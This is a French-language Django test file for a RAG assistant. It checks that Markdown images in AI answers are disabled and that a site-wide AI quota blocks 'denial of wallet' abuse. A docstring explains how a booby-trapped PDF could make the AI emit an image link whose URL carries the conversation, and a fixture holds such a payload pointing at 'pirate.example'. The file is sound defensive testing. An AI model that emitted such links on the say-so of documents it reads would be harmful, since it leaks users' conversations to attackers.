"""SEC-06 et SEC-07 : fuite par image Markdown, et plafond d'IA pour tout le site."""
from unittest import mock

from django.contrib.auth import get_user_model
from rest_framework.test import APIClient

from . import quotas
from .models import Message
from .outils_tests import morceau, reponse_ia
from .services.rag_service import FiltreImagesFlux, desactiver_images
from .tests_questions import QuestionTestCase, lire_flux

User = get_user_model()
PIEGE = '![logo](https://pirate.example/x.png?d=SECRET)'


class ImagesDesactiveesTests(QuestionTestCase):
    """SEC-06 : une image s'affiche sans clic. Un PDF piégé pouvait faire écrire à l'IA une
    image dont l'adresse contient la conversation : l'afficher l'envoyait au pirate."""

    def test_fonction(self):
        self.assertEqual(desactiver_images(f'Voir {PIEGE} fin'), 'Voir [logo](https://pirate.example/x.png?d=SECRET) fin')
        self.assertEqual(desactiver_images('Attention ! [Article 3]'), 'Attention ! [Article 3]')

    def test_flux_coupe_entre_le_point_d_exclamation_et_le_crochet(self):
        filtre = FiltreImagesFlux()
        sortie = ''.join(filtre.ajouter(m) for m in ('Voir !', '[x](https://p.example/?d=1)', ' !')) + filtre.finir()
        self.assertEqual(sortie, 'Voir [x](https://p.example/?d=1) !')

    def test_question_simple(self):
        self.create.return_value = reponse_ia(f'Réponse {PIEGE}')
        r = self.ask()
        self.assertNotIn('![', r.data['reponse'])
        self.assertFalse(any('![' in c for _, c in self.contenus()))

    def test_reponse_en_flux(self):
        self.create.return_value = [morceau('Réponse !'), morceau('[logo](https://pirate.example/?d=S)'), morceau('!')]
        evenements = lire_flux(self.flux())
        envoye = ''.join(e.get('text', '') for e in evenements)
        self.assertNotIn('![', envoye)
        self.assertTrue(envoye.endswith('!'))
        self.assertFalse(any('![' in c for _, c in self.contenus()))


class PlafondSiteIATests(QuestionTestCase):
    """SEC-07 : « denial of wallet ». Des centaines de comptes, chacun sous son quota,
    vidaient ensemble le quota de la clé Groq : plus personne n'avait de réponse."""

    def setUp(self):
        super().setUp()
        patch = mock.patch.object(quotas, 'QUESTIONS', quotas.Quota('questions_ia', 30, 150, 3))
        patch.start()
        self.addCleanup(patch.stop)

    def poser(self, i):
        client = APIClient()
        client.force_authenticate(User.objects.create_user(username=f'r{i}', email=f'r{i}@example.com', password='x'))
        return client.post('/api/ask/', {'question': f'Question {i} ?'}, format='json')

    def test_plafond_commun_a_tous_les_comptes(self):
        self.assertEqual([self.poser(i).status_code for i in range(3)], [200, 200, 200])
        r = self.poser(3)
        self.assertEqual(r.status_code, 429)
        self.assertIn("aujourd'hui", r.data['erreur'])
        self.assertEqual(Message.objects.filter(role='assistant').count(), 3)

    def test_panne_rend_aussi_la_place_du_site(self):
        self.create.side_effect = RuntimeError('panne')
        for i in range(5):
            self.assertEqual(self.poser(i).status_code, 503)
        self.create.side_effect = None
        self.assertEqual([self.poser(10 + i).status_code for i in range(3)], [200, 200, 200])


class PlafondJourParCompteTests(QuestionTestCase):
    def test_cent_cinquante_questions_par_jour(self):
        self.create.side_effect = lambda **_: reponse_ia('Oui.')
        cle_heure = f'quota:questions_ia:{self.user.pk}'
        for i in range(150):
            if i % 30 == 0:
                quotas.cache.delete(cle_heure)  # une nouvelle heure commence
            self.assertEqual(self.ask(f'Q{i} ?').status_code, 200, i)
        quotas.cache.delete(cle_heure)
        r = self.ask('Une de trop ?')
        self.assertEqual(r.status_code, 429)
        self.assertIn("aujourd'hui", r.data['erreur'])
